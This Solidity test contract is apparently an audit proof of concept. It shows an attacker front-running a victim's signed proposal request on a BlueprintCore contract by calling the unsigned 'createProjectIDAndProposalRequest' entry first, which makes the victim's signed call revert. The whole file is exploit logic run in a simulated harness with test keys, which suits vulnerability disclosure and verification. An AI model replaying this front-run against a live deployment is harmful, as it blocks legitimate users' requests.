// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_334_L06_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    address internal attacker = address(0xBEEF);

    function _sig(bytes32 projectId, string memory base64RecParam, string memory serverURL)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _signedProposalCall(bytes32 projectId, string memory base64RecParam, string memory serverURL)
        internal
        view
        returns (bytes memory)
    {
        bytes memory signature = _sig(projectId, base64RecParam, serverURL);
        return abi.encodeCall(
            BlueprintCore.createProjectIDAndProposalRequestWithSig,
            (projectId, base64RecParam, serverURL, signature)
        );
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 projectIdA = keccak256("victim-project-A");
        bytes32 projectIdB = keccak256("victim-project-B");
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://app.crestal.network";

        // Legitimate signed request for projectIdA succeeds before the attack.
        vm.prank(victim);
        bool okBefore = _probe(
            "signedProposalRequest",
            address(blueprint),
            _signedProposalCall(projectIdA, recParam, serverURL)
        );
        assertTrue(okBefore, "legitimate signed request should succeed before attack");

        // Attacker front-runs the victim's signed request for projectIdB using the unsigned entry.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(projectIdB, "attackerParams", serverURL);

        // The victim's fresh signed request for projectIdB now reverts because the attacker claimed it.
        vm.prank(victim);
        bool okAfter = _probe(
            "signedProposalRequest",
            address(blueprint),
            _signedProposalCall(projectIdB, recParam, serverURL)
        );
        assertFalse(okAfter, "victim signed request should be blocked by front-run");
    }
}
